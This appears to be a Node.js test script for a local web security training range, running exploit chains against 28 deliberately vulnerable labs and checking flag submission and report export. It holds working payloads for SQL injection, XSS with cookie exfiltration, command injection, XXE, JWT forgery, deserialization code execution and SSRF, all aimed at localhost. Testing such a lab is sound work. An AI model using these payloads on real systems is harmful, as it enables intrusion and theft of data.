'use strict';

/**
 * 端到端验证脚本：启动一套隔离端口的断界服务，真实执行 28 个关卡的利用链，
 * 通过控制台提交 flag，并验证进度、报告与数据脱敏。
 *
 * 用法：npm run verify
 */

const { spawn, execFile } = require('child_process');
const crypto = require('crypto');
const fs = require('fs');
const os = require('os');
const path = require('path');
const http = require('http');

const ROOT = path.join(__dirname, '..');
const { LABS } = require('../data/labs');
const { PROJECTS } = require('../data/projects');
const FLAGS = Object.fromEntries(LABS.map((lab) => [lab.id, lab.flag]));

const CPORT = Number(process.env.VERIFY_CONTROL_PORT || 28640 + Math.floor(Math.random() * 200));
const TPORT = CPORT + 1;
const CB = `http://127.0.0.1:${CPORT}`;
const TB = `http://127.0.0.1:${TPORT}`;
const VERIFY_DIR = fs.mkdtempSync(path.join(os.tmpdir(), 'breachlab-verify-'));
const PROGRESS_FILE = path.join(VERIFY_DIR, 'progress.json');

const results = [];
const sleep = (ms) => new Promise((resolve) => setTimeout(resolve, ms));

function record(id, ok, detail) {
  results.push({ id, ok, detail });
  console.log(`  ${ok ? 'PASS' : 'FAIL'}  ${id.padEnd(26)} ${detail || ''}`);
}

function expect(condition, message) {
  if (!condition) throw new Error(message);
}

function cookieFrom(res) {
  const list = typeof res.headers.getSetCookie === 'function' ? res.headers.getSetCookie() : [res.headers.get('set-cookie') || ''];
  return list.map((value) => value.split(';')[0]).filter(Boolean).join('; ');
}

async function readJson(res) {
  const text = await res.text();
  try {
    return JSON.parse(text);
  } catch {
    return { raw: text };
  }
}

async function login(username, password) {
  const res = await fetch(`${TB}/api/login`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
    body: new URLSearchParams({ username, password }).toString(),
  });
  const json = await readJson(res);
  expect(res.ok && json.ok, `登录失败：${username} ${JSON.stringify(json)}`);
  return cookieFrom(res);
}

function rawRequest(method, urlPath, headers = {}, body = '') {
  return new Promise((resolve, reject) => {
    const req = http.request({ host: '127.0.0.1', port: TPORT, path: urlPath, method, headers }, (res) => {
      const chunks = [];
      res.on('data', (chunk) => chunks.push(chunk));
      res.on('end', () => resolve({ status: res.statusCode, headers: res.headers, body: Buffer.concat(chunks).toString('utf8') }));
    });
    req.on('error', reject);
    if (body) req.write(body);
    req.end();
  });
}

function findChrome() {
  const candidates = [
    process.env.CHROME_PATH,
    'C:/Program Files/Google/Chrome/Application/chrome.exe',
    'C:/Program Files (x86)/Google/Chrome/Application/chrome.exe',
    'C:/Program Files (x86)/Microsoft/Edge/Application/msedge.exe',
    'C:/Program Files/Microsoft/Edge/Application/msedge.exe',
    '/usr/bin/google-chrome',
    '/usr/bin/chromium',
    '/usr/bin/chromium-browser',
    '/Applications/Google Chrome.app/Contents/MacOS/Google Chrome',
  ].filter(Boolean);
  return candidates.find((candidate) => fs.existsSync(candidate)) || null;
}

function chromeDump(url) {
  return new Promise((resolve) => {
    const chrome = findChrome();
    if (!chrome) return resolve(null);
    const profileDir = path.join(os.tmpdir(), `bl-verify-${crypto.randomBytes(5).toString('hex')}`);
    const args = [
      '--headless=new',
      '--disable-gpu',
      '--no-sandbox',
      '--disable-dev-shm-usage',
      '--disable-extensions',
      '--no-first-run',
      `--user-data-dir=${profileDir}`,
      '--virtual-time-budget=5000',
      '--dump-dom',
      url,
    ];
    execFile(chrome, args, { timeout: 15000, windowsHide: true, maxBuffer: 4 * 1024 * 1024 }, (error, stdout, stderr) => {
      try {
        fs.rmSync(profileDir, { recursive: true, force: true });
      } catch {
        /* ignore */
      }
      if (error) return resolve({ error: error.message + (stderr || '') });
      resolve({ stdout });
    });
  });
}

function extractFlag(text, id) {
  const expected = FLAGS[id];
  expect(String(text).includes(expected), `响应中未找到 ${id} 的 flag`);
  return expected;
}

// ─────────────────────────── 28 个关卡的利用链 ───────────────────────────

const exploits = {
  async 'recon-backup'() {
    const robots = await (await fetch(`${TB}/robots.txt`)).text();
    expect(robots.includes('/legacy/backup-2024/'), 'robots.txt 未包含 Disallow 路径');
    const config = await (await fetch(`${TB}/legacy/backup-2024/config.json`)).text();
    return extractFlag(config, 'recon-backup');
  },

  async 'http-debug'() {
    const res = await fetch(`${TB}/api/status`, { headers: { 'X-Debug': 'true' } });
    const text = await res.text();
    return extractFlag(text, 'http-debug');
  },

  async 'weak-password'() {
    const cookie = await login('admin', 'Starport@2024');
    const html = await (await fetch(`${TB}/dashboard`, { headers: { Cookie: cookie } })).text();
    return extractFlag(html, 'weak-password');
  },

  async 'idor-profile'() {
    const cookie = await login('lin.xiao', 'welcome123');
    const json = await readJson(await fetch(`${TB}/api/users/1000`, { headers: { Cookie: cookie } }));
    return extractFlag(json.privateNote || '', 'idor-profile');
  },

  async 'dir-traversal'() {
    const res = await fetch(`${TB}/docs/download?file=${encodeURIComponent('../lab-secret/traversal-flag.txt')}`);
    return extractFlag(await res.text(), 'dir-traversal');
  },

  async 'xss-reflected'() {
    const payload = "<script>document.querySelector('.search-echo').textContent=document.cookie</script>";
    const url = `${TB}/search?q=${encodeURIComponent(payload)}`;
    const res = await fetch(url);
    const html = await res.text();
    const setCookie = res.headers.getSetCookie ? res.headers.getSetCookie().join(';') : '';
    expect(html.includes(payload), '搜索页未原样反射 Payload');
    expect(setCookie.includes('sp_xss_flag='), '搜索页未设置 sp_xss_flag Cookie');
    const dump = await chromeDump(url);
    if (dump && dump.stdout) {
      return extractFlag(dump.stdout, 'xss-reflected');
    }
    // 没有本机 Chrome 时，退化为校验服务器侧反射与 Cookie 设置
    return extractFlag(decodeURIComponent(setCookie), 'xss-reflected');
  },

  async 'js-secret'() {
    const js = await (await fetch(`${TB}/assets/target.js`)).text();
    const match = js.match(/apiKey:\s*'([^']+)'/);
    expect(match, 'target.js 中未找到 apiKey');
    const json = await readJson(await fetch(`${TB}/api/internal/config-preview`, { headers: { 'X-Api-Key': match[1] } }));
    return extractFlag(json.flag || '', 'js-secret');
  },

  async 'sqli-login'() {
    const res = await fetch(`${TB}/api/login`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
      body: new URLSearchParams({ username: "admin' -- ", password: 'x' }).toString(),
    });
    const json = await readJson(res);
    expect(res.ok && json.ok && json.user && json.user.role === 'admin', 'SQL 注入登录未取得管理员会话');
    const cookie = cookieFrom(res);
    const html = await (await fetch(`${TB}/dashboard`, { headers: { Cookie: cookie } })).text();
    return extractFlag(html, 'sqli-login');
  },

  async 'sqli-union'() {
    const payload = "hardware' UNION SELECT 999, value, 0, name FROM secrets WHERE name='union_flag' -- ";
    const json = await readJson(await fetch(`${TB}/api/products?category=${encodeURIComponent(payload)}`));
    const names = (json.items || []).map((item) => item.name).join('\n');
    return extractFlag(names, 'sqli-union');
  },

  async 'csrf-email'() {
    const cookie = await login('lin.xiao', 'welcome123');
    // 1) 模拟账号设置页的正常 UI 请求：邮箱应成功修改，但不应触发 CSRF 关卡标记
    const manual = await readJson(await fetch(`${TB}/api/account/email`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json', 'X-Sp-Client': 'account-ui', Cookie: cookie },
      body: JSON.stringify({ email: 'manual-change@example.test' }),
    }));
    expect(manual.ok && manual.changed, '账号页正常修改邮箱失败');
    const manualHtml = await (await fetch(`${TB}/account`, { headers: { Cookie: cookie } })).text();
    expect(manualHtml.includes('manual-change@example.test'), '正常修改后的邮箱未写入账号页');
    expect(!manualHtml.includes(FLAGS['csrf-email']), '正常账号页修改邮箱不应触发 CSRF 关卡标记');
    // 2) 模拟跨站 HTML 表单：不带自定义头，端点接受表单编码并改绑邮箱
    const res = await fetch(`${TB}/api/account/email`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/x-www-form-urlencoded', Cookie: cookie },
      body: 'email=attacker%40evil.test',
    });
    const json = await readJson(res);
    expect(json.ok && json.changed, 'CSRF 邮箱改绑请求失败');
    const html = await (await fetch(`${TB}/account`, { headers: { Cookie: cookie } })).text();
    const attackerPage = await (await fetch(`${CB}/lab/csrf-attacker.html`)).text();
    expect(attackerPage.includes('/api/account/email') && attackerPage.includes('/api/config'), 'CSRF 攻击页面缺少动态目标配置或表单目标');
    return extractFlag(html, 'csrf-email');
  },

  async 'upload-html'() {
    const cookie = await login('lin.xiao', 'welcome123');
    const filename = 'verify-upload.html';
    const html = "<script>fetch('/api/upload/flag?file=" + filename + "').then(r=>r.text()).then(t=>document.body.textContent=t)</script>";
    const res = await fetch(`${TB}/api/upload?filename=${filename}`, {
      method: 'POST',
      headers: { 'Content-Type': 'image/png', Cookie: cookie },
      body: html,
    });
    const json = await readJson(res);
    expect(json.ok && json.url === `/uploads/${filename}`, '上传未成功');
    const served = await (await fetch(`${TB}/uploads/${filename}`)).text();
    expect(served.includes('/api/upload/flag'), '上传的 HTML 未被原样提供');
    const flagText = await (await fetch(`${TB}/api/upload/flag?file=${filename}`)).text();
    try {
      fs.rmSync(path.join(ROOT, 'labs', 'target', 'uploads', filename), { force: true });
    } catch {
      /* 清理测试上传文件失败不影响验证结论 */
    }
    return extractFlag(flagText, 'upload-html');
  },

  async 'command-injection'() {
    const host = process.platform === 'win32'
      ? '127.0.0.1 & type labs\\target\\lab-secret\\cmd-flag.txt'
      : '127.0.0.1; cat labs/target/lab-secret/cmd-flag.txt';
    const res = await fetch(`${TB}/api/ops/ping?host=${encodeURIComponent(host)}`);
    const json = await readJson(res);
    return extractFlag(json.output || '', 'command-injection');
  },

  async 'jwt-weak'() {
    const loginRes = await fetch(`${TB}/api/jwt/login`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ username: 'lin.xiao', password: 'welcome123' }),
    });
    const loginJson = await readJson(loginRes);
    expect(loginJson.token, '未取得普通 JWT');
    const b64 = (obj) => Buffer.from(JSON.stringify(obj)).toString('base64url');
    const h = b64({ alg: 'HS256', typ: 'JWT' });
    const p = b64({ sub: 1000, username: 'admin', role: 'admin', scope: 'api', exp: Math.floor(Date.now() / 1000) + 3600 });
    const s = crypto.createHmac('sha256', 'starport2024').update(`${h}.${p}`).digest('base64url');
    const json = await readJson(await fetch(`${TB}/api/admin/jwt-flag`, { headers: { Authorization: `Bearer ${h}.${p}.${s}` } }));
    return extractFlag(json.flag || '', 'jwt-weak');
  },

  async 'stored-xss'() {
    const payload = '<img src=x onerror="fetch(\'/api/xss/exfil?d=\'+encodeURIComponent(document.cookie))">';
    const body = new URLSearchParams({ title: '验证工单', body: payload });
    const res = await fetch(`${TB}/api/tickets`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
      body: body.toString(),
    });
    const json = await readJson(res);
    expect(res.ok && json.ok, `工单提交失败：${JSON.stringify(json)}`);
    const inbox = await readJson(await fetch(`${TB}/api/xss/inbox`));
    const joined = (inbox.items || []).map((item) => decodeURIComponent(item.data || '')).join('\n');
    return extractFlag(joined, 'stored-xss');
  },

  async 'ssrf-internal'() {
    const url = `${TB}/internal/ops/flag`;
    const direct = await fetch(url);
    expect(direct.status === 403, '直接访问内网接口应当被拒绝');
    const json = await readJson(await fetch(`${TB}/api/ssrf/fetch?url=${encodeURIComponent(url)}`));
    return extractFlag(json.body || '', 'ssrf-internal');
  },

  async 'xxe-import'() {
    const xml = '<?xml version="1.0"?><!DOCTYPE data [<!ENTITY xxe SYSTEM "file:///lab-secret/xxe-flag.txt">]><import><name>demo</name><note>&xxe;</note></import>';
    const json = await readJson(await fetch(`${TB}/api/xxe/import`, { method: 'POST', headers: { 'Content-Type': 'application/xml' }, body: xml }));
    return extractFlag((json.note || '') + (json.received || ''), 'xxe-import');
  },

  async 'ssti-preview'() {
    const probe = await readJson(await fetch(`${TB}/api/template/preview?name=${encodeURIComponent('{{7*7}}')}`));
    expect(String(probe.rendered).includes('49'), '模板表达式未被求值');
    const json = await readJson(await fetch(`${TB}/api/template/preview?name=${encodeURIComponent('{{secrets.sstiFlag}}')}`));
    return extractFlag(json.rendered || '', 'ssti-preview');
  },

  async 'race-coupon'() {
    const cookie = await login('lin.xiao', 'welcome123');
    await fetch(`${TB}/api/race/reset`, { method: 'POST', headers: { Cookie: cookie } });
    const one = () => fetch(`${TB}/api/race/redeem`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json', Cookie: cookie },
      body: JSON.stringify({ coupon: 'WELCOME100' }),
    }).then((res) => res.json());
    const outcomes = await Promise.all(Array.from({ length: 12 }, one));
    expect(outcomes.filter((item) => item.ok).length >= 10, `并发成功数不足：${outcomes.filter((item) => item.ok).length}`);
    const wallet = await readJson(await fetch(`${TB}/api/race/wallet`, { headers: { Cookie: cookie } }));
    expect(wallet.balance >= 1000, `余额不足：${wallet.balance}`);
    return extractFlag(wallet.flag || '', 'race-coupon');
  },

  async 'prototype-pollution'() {
    const pollution = await fetch(`${TB}/api/settings/merge`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: '{"__proto__":{"isAdmin":true}}',
    });
    expect(pollution.ok, '原型污染请求失败');
    const json = await readJson(await fetch(`${TB}/api/admin/pollution-flag`));
    return extractFlag(json.flag || '', 'prototype-pollution');
  },

  async 'mass-assignment'() {
    const cookie = await login('lin.xiao', 'welcome123');
    const update = await fetch(`${TB}/api/profile/update`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json', Cookie: cookie },
      body: JSON.stringify({ displayName: '林晓', role: 'admin' }),
    });
    const updateJson = await readJson(update);
    expect(updateJson.ok && updateJson.user.role === 'admin', '批量赋值未修改 role');
    const json = await readJson(await fetch(`${TB}/api/admin/mass-flag`, { headers: { Cookie: cookie } }));
    return extractFlag(json.flag || '', 'mass-assignment');
  },

  async 'graphql-introspection'() {
    const intro = await readJson(await fetch(`${TB}/api/graphql`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ query: '{__schema{types{name fields{name}}}}' }),
    }));
    expect(JSON.stringify(intro).includes('systemFlag'), '内省结果未暴露 systemFlag');
    const json = await readJson(await fetch(`${TB}/api/graphql`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ query: '{systemFlag}' }),
    }));
    return extractFlag(json.data && json.data.systemFlag, 'graphql-introspection');
  },

  async 'jwt-kid'() {
    const robots = await (await fetch(`${TB}/robots.txt`)).text();
    const b64 = (obj) => Buffer.from(JSON.stringify(obj)).toString('base64url');
    const h = b64({ alg: 'HS256', typ: 'JWT', kid: '../public/robots.txt' });
    const p = b64({ sub: 1000, username: 'admin', role: 'admin', scope: 'api', exp: Math.floor(Date.now() / 1000) + 3600 });
    const s = crypto.createHmac('sha256', robots).update(`${h}.${p}`).digest('base64url');
    const json = await readJson(await fetch(`${TB}/api/admin/jwt-kid-flag`, { headers: { Authorization: `Bearer ${h}.${p}.${s}` } }));
    return extractFlag(json.flag || '', 'jwt-kid');
  },

  async 'blind-sqli'() {
    const check = async (condition) => {
      const payload = `hardware' AND ${condition} -- `;
      const json = await readJson(await fetch(`${TB}/api/products?category=${encodeURIComponent(payload)}`));
      return Array.isArray(json.items) && json.items.length > 0;
    };
    const target = "(SELECT value FROM secrets WHERE name='blind_flag')";
    const length = Number(await (async () => {
      let low = 1;
      let high = 80;
      while (low < high) {
        const mid = Math.floor((low + high) / 2);
        if (await check(`length(${target}) > ${mid}`)) low = mid + 1;
        else high = mid;
      }
      return low;
    })());
    let flag = '';
    for (let i = 1; i <= length; i += 1) {
      let low = 32;
      let high = 126;
      while (low < high) {
        const mid = Math.floor((low + high) / 2);
        if (await check(`unicode(substr(${target},${i},1)) > ${mid}`)) low = mid + 1;
        else high = mid;
      }
      flag += String.fromCharCode(low);
    }
    return extractFlag(flag, 'blind-sqli');
  },

  async 'deserialization'() {
    const payload = {
      profile: "_$$ND_FUNC$$_function(){const fs=require('fs');const v=fs.readFileSync('labs/target/lab-secret/deser-flag.txt','utf8');require('http').get('http://127.0.0.1:" + TPORT + "/api/deser/exfil?d='+encodeURIComponent(v));return {ok:true};}()",
    };
    const res = await fetch(`${TB}/api/deser/import`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(payload),
    });
    expect(res.ok, `反序列化请求失败：${await res.text()}`);
    let data = '';
    for (let attempt = 0; attempt < 10; attempt += 1) {
      await sleep(250);
      const inbox = await readJson(await fetch(`${TB}/api/deser/inbox`));
      data = (inbox.items || []).map((item) => item.data || '').join('\n');
      if (data.includes(FLAGS.deserialization)) break;
    }
    return extractFlag(data, 'deserialization');
  },

  async 'ssrf-cloud'() {
    const meta = await readJson(await fetch(`${TB}/api/ssrf/fetch?url=${encodeURIComponent(`${TB}/internal/cloud/meta`)}`));
    const body = JSON.parse(meta.body || '{}');
    expect(body.token, '元数据响应中未找到 token');
    const json = await readJson(await fetch(`${TB}/internal/cloud/secrets`, { headers: { Authorization: `Bearer ${body.token}` } }));
    return extractFlag(json.flag || '', 'ssrf-cloud');
  },

  async 'ci-token'() {
    const backup = await (await fetch(`${TB}/static/backup/app-config.js.bak`)).text();
    const match = backup.match(/deployToken:\s*"([^"]+)"/);
    expect(match, '备份文件中未找到 deployToken');
    const json = await readJson(await fetch(`${TB}/api/ci/deploy`, { method: 'POST', headers: { 'X-Deploy-Token': match[1] } }));
    return extractFlag(json.flag || '', 'ci-token');
  },

  async 'oauth-redirect'() {
    const cookie = await login('admin', 'Starport@2024');
    const redirectUri = `${TB}/open?to=/oauth/leak`;
    const authUrl = `${TB}/oauth/authorize?` + new URLSearchParams({ client_id: 'portal', response_type: 'code', state: 'verify', redirect_uri: redirectUri }).toString();
    let res = await fetch(authUrl, { headers: { Cookie: cookie }, redirect: 'manual' });
    expect(res.status === 302, '授权端点未返回 302');
    const first = res.headers.get('location');
    expect(first && first.startsWith(`${TB}/open`), '授权端点未跳转到 /open');
    res = await fetch(first, { redirect: 'manual' });
    expect(res.status === 302, '/open 未返回 302');
    const second = res.headers.get('location');
    expect(second && second.startsWith(`${TB}/oauth/leak`), '/open 未跳转到 /oauth/leak');
    const leakHtml = await (await fetch(second)).text();
    const codeMatch = leakHtml.match(/id="leaked">([^<]+)</);
    expect(codeMatch, '泄露页面未包含授权码');
    const tokenJson = await readJson(await fetch(`${TB}/oauth/token`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ grant_type: 'authorization_code', client_id: 'portal', code: codeMatch[1] }),
    }));
    expect(tokenJson.access_token, '换取 access_token 失败');
    const json = await readJson(await fetch(`${TB}/api/admin/oauth-flag`, { headers: { Authorization: `Bearer ${tokenJson.access_token}` } }));
    return extractFlag(json.flag || '', 'oauth-redirect');
  },

  async 'gateway-bypass'() {
    const direct = await rawRequest('GET', '/api/admin/gateway-flag');
    expect(direct.status === 403, '直接访问网关后端接口应当被拒绝');
    const res = await rawRequest('GET', '/gw/public/../admin/gateway-flag');
    expect(res.status === 200, `/gw/public/../admin/gateway-flag 返回 ${res.status}`);
    return extractFlag(res.body, 'gateway-bypass');
  },
};

// ─────────────────────────── 主流程 ───────────────────────────

async function waitForServer(child) {
  let logs = '';
  child.stdout.on('data', (chunk) => { logs += chunk.toString(); });
  child.stderr.on('data', (chunk) => { logs += chunk.toString(); });
  const deadline = Date.now() + 20000;
  while (Date.now() < deadline) {
    if (child.exitCode !== null) throw new Error(`服务提前退出：${logs}`);
    try {
      const res = await fetch(`${CB}/healthz`, { signal: AbortSignal.timeout(800) });
      if (res.ok) return;
    } catch {
      /* 继续等待 */
    }
    await sleep(200);
  }
  throw new Error(`等待服务启动超时：${logs}`);
}

async function verifyControlPlane() {
  const bootstrap = await readJson(await fetch(`${CB}/api/bootstrap`));
  expect(Array.isArray(bootstrap.labs) && bootstrap.labs.length === 28, 'bootstrap 关卡数量不是 28');
  expect(bootstrap.labs.every((lab) => !Object.prototype.hasOwnProperty.call(lab, 'flag')), 'bootstrap 泄露了 flag 字段');
  expect(bootstrap.guides.length === 18, 'bootstrap 指南数量不是 18');
  expect(bootstrap.projects.length === 11, 'bootstrap 项目数量不是 11');
  expect(bootstrap.meta.totalXp === 9410, `总 XP 不是 9410：${bootstrap.meta.totalXp}`);
  expect(bootstrap.projects.some((project) => project.id === 'p11-python-toolkit' && project.milestones.length === 4), 'Python 实战项目缺失');
  expect(bootstrap.pythonModule && bootstrap.pythonModule.lessons.length === 10, 'Python 独立模块课时数量不是 10');
  expect(bootstrap.pythonModule.lessons.every((lesson) => !Object.prototype.hasOwnProperty.call(lesson, 'html')), 'bootstrap 不应下发 Python 课时正文');
  expect(bootstrap.pythonModule.env && typeof bootstrap.pythonModule.env.ok === 'boolean', 'Python 环境检查结果缺失');
  expect(!bootstrap.guides.some((guide) => guide.slug === 'python-scripting'), 'Python 教学不应混入通用指南');

  const guide = await readJson(await fetch(`${CB}/api/guides/sql-injection`));
  expect(guide.html.includes('class="code-block"') && Array.isArray(guide.toc) && guide.toc.length > 5, '指南内容或目录未正确生成');
  const removedGuide = await fetch(`${CB}/api/guides/python-scripting`);
  expect(removedGuide.status === 404, 'Python 教学不应再作为通用指南提供');
  const pythonLesson = await readJson(await fetch(`${CB}/api/python/recon`));
  expect(pythonLesson.html.includes('scripts/python/01_recon.py') && pythonLesson.toc.length >= 4, 'Python 独立课时内容未正确生成');
  const pythonStatus = await readJson(await fetch(`${CB}/api/python/status`));
  expect(pythonStatus.ok && typeof pythonStatus.pythonEnv.ok === 'boolean', 'Python 环境状态接口异常');

  console.log('\n[控制面] 附加功能验证');
  const lesson = await readJson(await fetch(`${CB}/api/progress/lesson`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ slug: 'learning-path', done: true }),
  }));
  expect(lesson.ok && lesson.state.stats.lessonsDone === 1, '标记指南已读失败');
  const projectId = PROJECTS[0].id;
  const milestoneId = PROJECTS[0].milestones[0].id;
  const milestone = await readJson(await fetch(`${CB}/api/progress/project`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ projectId, milestoneId, done: true }),
  }));
  expect(milestone.ok && milestone.state.stats.milestonesDone === 1, '项目里程碑完成失败');
  const pythonProgress = await readJson(await fetch(`${CB}/api/progress/python`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ slug: 'recon', done: true }),
  }));
  expect(pythonProgress.ok && pythonProgress.state.stats.pythonDone === 1, 'Python 独立课时进度记录失败');
  const pythonProgressUndo = await readJson(await fetch(`${CB}/api/progress/python`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ slug: 'recon', done: false }),
  }));
  expect(pythonProgressUndo.ok && pythonProgressUndo.state.stats.pythonDone === 0, 'Python 独立课时进度取消失败');
  const note = await readJson(await fetch(`${CB}/api/labs/sqli-login/note`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ text: '验证笔记：根因、利用与修复。' }),
  }));
  expect(note.ok && note.state.notes['sqli-login'], '关卡笔记保存失败');
  const reportSave = await readJson(await fetch(`${CB}/api/report`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ patch: { tester: '自动验证脚本', summary: '' } }),
  }));
  expect(reportSave.ok && reportSave.state.report.tester === '自动验证脚本', '报告草稿保存失败');

  const exportRes = await fetch(`${CB}/api/report/export`);
  const markdown = await exportRes.text();
  const findingCount = (markdown.match(/^### F-\d+/gm) || []).length;
  expect(findingCount === 28, `导出报告发现数量不是 28（实际 ${findingCount}）`);
  expect(markdown.includes('# 星港科技 Web 应用渗透测试报告'), '导出报告缺少标题');
  expect(markdown.includes('自动验证脚本'), '导出报告缺少测试人员');
  const leakedFlags = Object.values(FLAGS).filter((flag) => markdown.includes(flag));
  expect(leakedFlags.length === 0, `导出报告泄露了真实 flag：${leakedFlags.join(', ')}`);
  record('control-plane', true, `28 关进度、指南、Python 独立课时、里程碑、笔记、报告导出（${markdown.length} 字符）均正常`);

  const state = await readJson(await fetch(`${CB}/api/state`));
  const expectedXp = LABS.reduce((sum, lab) => sum + lab.points, 0) + 20 + 25;
  expect(state.state.stats.labsSolved === 28, `通关数不是 28（实际 ${state.state.stats.labsSolved}）`);
  expect(state.state.xp === expectedXp, `XP 不一致：期望 ${expectedXp}，实际 ${state.state.xp}`);
  record('scoring', true, `28 关满分 + 指南 20 + 里程碑 25 = ${expectedXp} XP，军衔「${state.state.rank.name}」`);
}

async function main() {
  console.log(`\n断界 BreachLab · 端到端验证`);
  console.log(`控制台 ${CB} · 靶场 ${TB}\n`);

  const child = spawn(process.execPath, ['server.js'], {
    cwd: ROOT,
    env: {
      ...process.env,
      PORT: String(CPORT),
      TARGET_PORT: String(TPORT),
      BREACHLAB_PROGRESS: PROGRESS_FILE,
      CONTROL_PUBLIC_URL: CB,
      TARGET_PUBLIC_URL: TB,
      TARGET_INTERNAL_URL: TB,
    },
    stdio: ['ignore', 'pipe', 'pipe'],
  });

  try {
    await waitForServer(child);
    console.log('[靶场] 逐个执行利用链并提交 flag');
    for (const lab of LABS.slice().sort((a, b) => a.order - b.order)) {
      const started = Date.now();
      try {
        const flag = await exploits[lab.id]();
        const submit = await readJson(await fetch(`${CB}/api/labs/${lab.id}/submit`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ flag }),
        }));
        expect(submit.correct === true, `flag 未被控制台接受：${JSON.stringify(submit).slice(0, 160)}`);
        expect(submit.firstSolve === true && submit.points === lab.points, '首次通关积分不正确');
        record(lab.id, true, `${flag}  +${submit.points} XP  ${Date.now() - started}ms`);
      } catch (error) {
        record(lab.id, false, error.message);
      }
    }

    const failed = results.filter((item) => !item.ok);
    if (!failed.length) {
      try {
        await verifyControlPlane();
      } catch (error) {
        record('control-plane', false, error.message);
      }
    } else {
      console.log('\n存在失败关卡，跳过控制面附加验证。');
    }

    const allFailed = results.filter((item) => !item.ok);
    console.log('\n─────────────────────────────────────────────');
    console.log(`结果：${results.length - allFailed.length} / ${results.length} 项通过`);
    if (allFailed.length) {
      for (const item of allFailed) console.log(`  FAIL  ${item.id}: ${item.detail}`);
      process.exitCode = 1;
    } else {
      console.log('全部 28 个关卡、控制面 API 与报告导出验证通过。');
    }
  } catch (error) {
    console.error('验证启动失败：', error.message);
    process.exitCode = 1;
  } finally {
    try { child.kill(); } catch { /* ignore */ }
    await sleep(300);
    try { fs.rmSync(VERIFY_DIR, { recursive: true, force: true }); } catch { /* ignore */ }
  }
}

main();
